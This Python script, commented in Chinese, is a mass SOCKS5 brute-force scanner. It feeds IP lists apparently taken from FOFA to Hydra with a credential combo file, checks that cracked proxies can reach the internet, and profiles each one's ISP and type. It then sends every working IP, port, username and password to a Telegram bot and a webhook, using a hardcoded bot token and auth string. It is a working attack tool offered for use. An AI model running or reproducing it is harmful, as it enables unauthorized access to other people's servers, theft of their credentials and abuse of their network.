import asyncio
import aiohttp
import time
import os
import re
import sys
import random
from aiohttp_socks import ProxyConnector
from datetime import datetime

# ================= 配置区 =================
TG_BOT_TOKEN = "8517647551:AAEosyUg4hcmy1hy4mdiKoo-M9sg9ZqRSAY"
TG_CHAT_ID = "6977085303"
WEBHOOK_URL = "https://wepush.yhe8714.workers.dev/wxsend"
WEBHOOK_AUTH = "hy248624"

# 字典文件名 (格式: user:pass)
COMBO_FILE = "combo.txt"

# 测速 URL
CHECK_URL = "http://www.google.com/generate_204"

# 运行日志：脚本同级目录，每行带时间戳、写完立即落盘
LOG_FILE = "s5hydra_run.log"
# 当前状态：只写一行，随时打开就知道卡在哪个 IP、哪个阶段
CURRENT_FILE = "s5hydra_current.txt"
# 中断时未处理完的 IP 列表（IP:端口，每行一个）
REMAINING_FILE = "s5hydra_remaining.txt"
# 心跳间隔（秒）：Hydra 单个 IP 最长等 5 分钟，期间没日志会以为卡死，
# 每 60 秒记一行心跳，证明还在跑、卡在哪个阶段、已耗时多久
HEARTBEAT_SECONDS = 60
# ==========================================

TOTAL_IPS = 0
FINISHED_IPS = 0
SUCCESS_COUNT = 0
START_TIME = time.time()

# ---------------- 运行日志 / 当前状态 ----------------
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
LOG_PATH = os.path.join(BASE_DIR, LOG_FILE)
CURRENT_PATH = os.path.join(BASE_DIR, CURRENT_FILE)
CURRENT_IP = ""
CURRENT_STAGE = ""
CURRENT_IDX = 0
STAGE_START = time.time()


def log(msg):
    """打印 + 写日志文件（带时间戳，每行立即落盘，中断也不丢）。"""
    line = f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] {msg}"
    print(line, flush=True)
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(line + "\n")
            f.flush()
    except OSError:
        pass


def set_stage(ip, stage, idx=0):
    """切换阶段：记下当前 IP/阶段/开始时间，写日志 + 更新当前状态文件。"""
    global CURRENT_IP, CURRENT_STAGE, CURRENT_IDX, STAGE_START
    CURRENT_IP, CURRENT_STAGE, CURRENT_IDX = ip, stage, idx
    STAGE_START = time.time()
    try:
        with open(CURRENT_PATH, "w", encoding="utf-8") as f:
            f.write(f"时间: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"当前 IP: {ip}\n")
            f.write(f"阶段: {stage}\n")
            if TOTAL_IPS:
                f.write(f"进度: {idx}/{TOTAL_IPS}（已完成 {FINISHED_IPS} 个）\n")
            f.write("说明: 日志文件 s5hydra_run.log 的最后几行就是卡住的位置。\n")
    except OSError:
        pass
    log(f"[阶段] {ip} | {stage}")


async def heartbeat():
    """每 60 秒记一行心跳：还在跑、卡在哪个 IP/阶段、该阶段已耗时多久。"""
    while True:
        await asyncio.sleep(HEARTBEAT_SECONDS)
        if CURRENT_IP:
            elapsed = time.time() - STAGE_START
            log(f"[心跳] 仍在处理 {CURRENT_IP} | 阶段: {CURRENT_STAGE} | "
                f"该阶段已耗时 {elapsed:.0f}s | 进度 {CURRENT_IDX}/{TOTAL_IPS} "
                f"（已完成 {FINISHED_IPS} 个，成功 {SUCCESS_COUNT} 个）")

def load_resources():
    """加载 IP 列表，字典交由 Hydra 直接读取。

    自动识别多种格式（你给的 8 行样本就是第 5 种）：
      8列 FOFA: IP|端口|国家|区域|城市|ASN|组织|主机名
      6列 FOFA: 国家|区域|城市|ASN|组织|IP:端口
      4/5列:    IP|端口|国家|[区域]|城市（无 ASN，成功后在线补）
      2列:      IP|端口
      1列:      IP:端口   <- 你现在的 socks5_list.txt 就是这种
    原代码只认 len(parts) >= 2 的 '|' 格式，IP:端口这种行会被直接跳过，
    载入 0 个 IP；文件里没有国家/城市/ASN 时先留 "未知"，成功后在线补。
    """
    ips = []
    try:
        with open('socks5_list.txt', 'r', encoding='utf-8') as f:
            for line in f:
                stripped = line.strip()
                if not stripped or 'IP地址' in stripped or '---' in stripped:
                    continue
                parts = [x.strip() for x in stripped.split('|')]
                ip = port = None
                country = city = asn = "未知"
                if len(parts) >= 7:
                    # FOFA 8 列：parts[3]=区域, parts[4]=城市, parts[5]=ASN
                    ip, port = parts[0], parts[1]
                    country = parts[2] or "未知"
                    city = (parts[4] or parts[3]) or "未知"
                    asn = parts[5] or "未知"
                elif len(parts) == 6 and ':' in parts[-1]:
                    # FOFA 6 列：国家|区域|城市|ASN|组织|IP:端口
                    host, pp = parts[-1].rsplit(':', 1)
                    ip, port = host.strip(), pp.strip()
                    country = parts[0] or "未知"
                    city = (parts[2] or parts[1]) or "未知"
                    asn = parts[3] or "未知"
                elif len(parts) >= 4:
                    ip, port = parts[0], parts[1]
                    country = parts[2] or "未知"
                    city = (parts[4] if len(parts) >= 5 and parts[4] else parts[3]) or "未知"
                elif len(parts) >= 2:
                    ip, port = parts[0], parts[1]
                elif ':' in stripped:
                    ip, port = stripped.rsplit(':', 1)
                if not ip or not port:
                    continue
                ip_match = re.search(r'(\d{1,3}(?:\.\d{1,3}){3})', ip)
                port_match = re.search(r'(\d+)', port)
                if not ip_match or not port_match:
                    continue
                ip, port = ip_match.group(1), port_match.group(1)
                if asn != "未知" and asn.isdigit():
                    asn = f"AS{asn}"
                ips.append({"ip": ip, "port": port,
                            "country": country, "city": city, "asn": asn})
        return ips
    except FileNotFoundError:
        print("❌ 找不到文件: socks5_list.txt")
        sys.exit(1)

async def send_notify(content, title="🎯 发现可用 SOCKS5 节点"):
    """发送 TG 与 Webhook 通知 (适配标准 JSON 模板)"""
    timestamp_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    async with aiohttp.ClientSession() as session:
        # Telegram 发送
        tg_api = f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage"
        tg_task = session.post(
            tg_api, 
            json={"chat_id": TG_CHAT_ID, "text": content}, 
            timeout=10
        )
        
        # Webhook 发送
        web_headers = {
            "Authorization": WEBHOOK_AUTH, 
            "Content-Type": "application/json"
        }
        web_payload = {
            "title": title,
            "content": content,
            "timestamp": timestamp_str
        }
        wh_task = session.post(
            WEBHOOK_URL, 
            json=web_payload, 
            headers=web_headers, 
            timeout=10
        )
        
        await asyncio.gather(tg_task, wh_task, return_exceptions=True)

async def verify_and_speedtest(ip, port, user, pwd):
    """测试实际连通性"""
    proxy_url = f"socks5://{user}:{pwd}@{ip}:{port}"
    connector = ProxyConnector.from_url(proxy_url)
    
    try:
        async with aiohttp.ClientSession(connector=connector) as session:
            start_t = time.time()
            async with session.get(CHECK_URL, timeout=10) as resp:
                if resp.status in [200, 204]:
                    return True, (time.time() - start_t) * 1000, proxy_url
    except:
        pass
    return False, 0, proxy_url

async def get_ip_type(ip):
    """调用免鉴权 API 检测 IP 的宽带类型，同时返回国家/城市/ASN。

    返回 (ip_type, isp, country, city, asn)；失败时后三项为 "未知"。
    ip-api.com 的 as 字段形如 "AS15169 Google LLC"，直接可用。
    只在节点真正可用时调用一次，失败节点不查，避免免费版 45次/分钟限流。
    """
    url = (f"http://ip-api.com/json/{ip}"
           "?fields=status,mobile,proxy,hosting,isp,org,as,country,city")
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(url, timeout=8) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    if data.get("status") == "success":
                        isp = data.get("isp") or data.get("org") or "未知ISP"
                        if data.get("hosting"):
                            ip_type = "🖥️ 机房/数据中心 (Datacenter)"
                        elif data.get("mobile"):
                            ip_type = "📱 移动蜂窝网络 (Cellular)"
                        elif data.get("proxy"):
                            ip_type = "🛡️ 代理/VPN节点 (Proxy)"
                        else:
                            ip_type = "🏠 家庭/企业宽带 (Residential)"
                        return (ip_type, isp,
                                data.get("country") or "未知",
                                data.get("city") or "未知",
                                data.get("as") or "未知")
    except Exception:
        pass
    return "❓ 未知类型", "未知ISP", "未知", "未知", "未知"

async def run_hydra(ip_info):
    """调用本地 Hydra 进行账密组合爆破"""
    ip = ip_info['ip']
    port = ip_info['port']
    
    set_stage(f"{ip}:{port}", "Hydra 爆破中（最长等 5 分钟）", CURRENT_IDX)
    hydra_start = time.time()
    log(f"[Hydra 开始] {ip}:{port} | 字典: {COMBO_FILE} | 并发 20")

    cmd = [
        "hydra", "-C", COMBO_FILE, "-s", port, 
        "-t", "20", "-f", "-I", ip, "socks5"
    ]
    
    process = await asyncio.create_subprocess_exec(
        *cmd,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.PIPE
    )

    try:
        stdout, _ = await asyncio.wait_for(process.communicate(), timeout=300)  # 5分钟超时
    except asyncio.TimeoutError:
        process.kill()
        log(f"⚠️ IP {ip} Hydra 爆破超时 (5min)，已终止。")
        return None

    output = stdout.decode('utf-8', errors='ignore')
    log(f"[Hydra 结束] {ip}:{port} | 耗时 {time.time() - hydra_start:.1f}s")

    for line in output.splitlines():
        if "login:" in line and "password:" in line:
            match = re.search(r'login:\s*(.*?)\s+password:\s*(.*)', line)
            if match:
                return match.group(1).strip(), match.group(2).strip()
    return None

async def process_ip(ip_info, current_idx, total_ips):
    global FINISHED_IPS, SUCCESS_COUNT
    
    log(f"▶️ [进度: {current_idx}/{total_ips}] 开始扫描 IP: {ip_info['ip']}:{ip_info['port']}")
    set_stage(f"{ip_info['ip']}:{ip_info['port']}", "开始扫描", current_idx)

    credentials = await run_hydra(ip_info)
    
    if credentials:
        user, pwd = credentials
        log(f"[Hydra 命中] {ip_info['ip']}:{ip_info['port']} | 账号: {user}（密码不记日志）")
        set_stage(f"{ip_info['ip']}:{ip_info['port']}", "验证出口（测速）", current_idx)
        
        is_valid, latency, p_url = await verify_and_speedtest(ip_info['ip'], ip_info['port'], user, pwd)
        
        if is_valid:
            # === 获取IP类型与ISP/归属地信息 ===
            set_stage(f"{ip_info['ip']}:{ip_info['port']}", "指纹识别（查归属地/ASN）", current_idx)
            ip_type, real_isp, geo_country, geo_city, geo_asn = await get_ip_type(ip_info['ip'])
            # 文件里没有 / 是"未知"的字段，用在线查询补上；文件里已有的优先保留
            if ip_info.get("country") in (None, "", "未知") and geo_country != "未知":
                ip_info["country"] = geo_country
            if ip_info.get("city") in (None, "", "未知") and geo_city != "未知":
                ip_info["city"] = geo_city
            if ip_info.get("asn") in (None, "", "未知") and geo_asn != "未知":
                ip_info["asn"] = geo_asn
            print(f"🌍 归属地: {ip_info['country']} {ip_info['city']} | ASN: {ip_info['asn']}")
            
            SUCCESS_COUNT += 1
            log(f"✅ 节点完全可用! {ip_info['ip']}:{ip_info['port']} [{latency:.1f}ms] | {ip_type} | {ip_info['country']} {ip_info['city']} | {ip_info['asn']}")
            
            report = (
                f"【获取到socks5】\n"
                f"IP：{ip_info['ip']}\n"
                f"端口：{ip_info['port']}\n"
                f"账号：{user}\n"
                f"密码：{pwd}\n\n"
                f"{p_url}\n\n"
                f"TG一键连接 (https://t.me/socks?server={ip_info['ip']}&port={ip_info['port']}&user={user}&pass={pwd})\n"
                f"延迟: {latency:.2f} ms | 测速: 正常\n"
                f"节点类型: {ip_type}\n"
                f"ISP识别: {real_isp}\n"
                f"进度: {current_idx}/{total_ips}\n"
                f"【归属地：{ip_info['country']} {ip_info['city']}】-【录入ASN：{ip_info['asn']}】"
            )
            await send_notify(report)
        else:
            log(f"❌ 虚假节点: {ip_info['ip']}:{ip_info['port']} 鉴权通过，但无实际网络出口权限。")
    else:
        log(f"⚪ 爆破完毕: {ip_info['ip']}:{ip_info['port']} 未找到匹配的账号密码。")
        
    FINISHED_IPS += 1
    log(f"[完成] {ip_info['ip']}:{ip_info['port']} | 已完成 {FINISHED_IPS}/{total_ips} | 成功 {SUCCESS_COUNT} 个")

async def status_reporter():
    """定时汇报"""
    while True:
        await asyncio.sleep(7200)
        run_sec = time.time() - START_TIME
        report = (
            f"已运行: {run_sec//3600:.0f}小时{(run_sec%3600)//60:.0f}分\n"
            f"总进度: {FINISHED_IPS}/{TOTAL_IPS} ({(FINISHED_IPS/TOTAL_IPS*100):.1f}%)\n"
            f"有效节点: {SUCCESS_COUNT} 个"
        )
        await send_notify(report, title="⏰ 爆破进度定时汇报")

async def main():
    global TOTAL_IPS
    
    if not os.path.exists(COMBO_FILE):
        print(f"❌ 错误: 找不到字典文件 {COMBO_FILE}，请确认已创建！")
        return
        
    log("=" * 50)
    log("🚀 SOCKS5 爆破扫描器 (V4 带类型侦测)")
    log(f"📅 启动时间: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    ips = load_resources()
    TOTAL_IPS = len(ips)
    log(f"📦 载入 IP: {TOTAL_IPS} 个 | 字典模式: user:pass")
    log(f"📝 日志文件: {LOG_PATH}（每行立即落盘，中断后看最后几行就知道卡在哪）")
    log("=" * 50)

    if TOTAL_IPS == 0:
        log("❌ 错误：IP 列表为空。")
        return

    asyncio.create_task(status_reporter())
    asyncio.create_task(heartbeat())

    try:
        for idx, ip_info in enumerate(ips, 1):
            await process_ip(ip_info, idx, TOTAL_IPS)

            if idx < TOTAL_IPS:
                cooldown_time = random.randint(3, 5)
                set_stage(f"{ip_info['ip']}:{ip_info['port']}", f"冷却中（{cooldown_time}s 后下一个）", idx)
                await asyncio.sleep(cooldown_time)
    except KeyboardInterrupt:
        remaining = ips[FINISHED_IPS:]
        remaining_path = os.path.join(BASE_DIR, REMAINING_FILE)
        with open(remaining_path, 'w', encoding='utf-8') as f:
            for r in remaining:
                f.write(f"{r['ip']}:{r['port']}\n")
        log("=" * 50)
        log(f"🛑 手动停止（Ctrl+C）| 已完成 {FINISHED_IPS}/{TOTAL_IPS} | 成功 {SUCCESS_COUNT} 个")
        log(f"🛑 卡在: {CURRENT_IP} | 阶段: {CURRENT_STAGE}")
        log(f"🛑 未处理完的 {len(remaining)} 个 IP 已保存至: {remaining_path}")
        log("🛑 下次把剩余 IP 换成 socks5_list.txt 再跑即可继续；日志文件: " + LOG_PATH)
        return
    except Exception:
        import traceback
        log("[异常] 程序发生未预期异常：")
        log(traceback.format_exc())
        raise

    final_msg = f"🏁 **所有任务执行完毕**\n共处理 IP: {TOTAL_IPS}\n成功找到: {SUCCESS_COUNT} 个。"
    log(final_msg)
    await send_notify(final_msg, title="🏁 爆破任务完成")

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        log(f"🛑 手动停止脚本。| 已完成 {FINISHED_IPS}/{TOTAL_IPS} | 成功 {SUCCESS_COUNT} 个 | 卡在: {CURRENT_IP} | 阶段: {CURRENT_STAGE}")
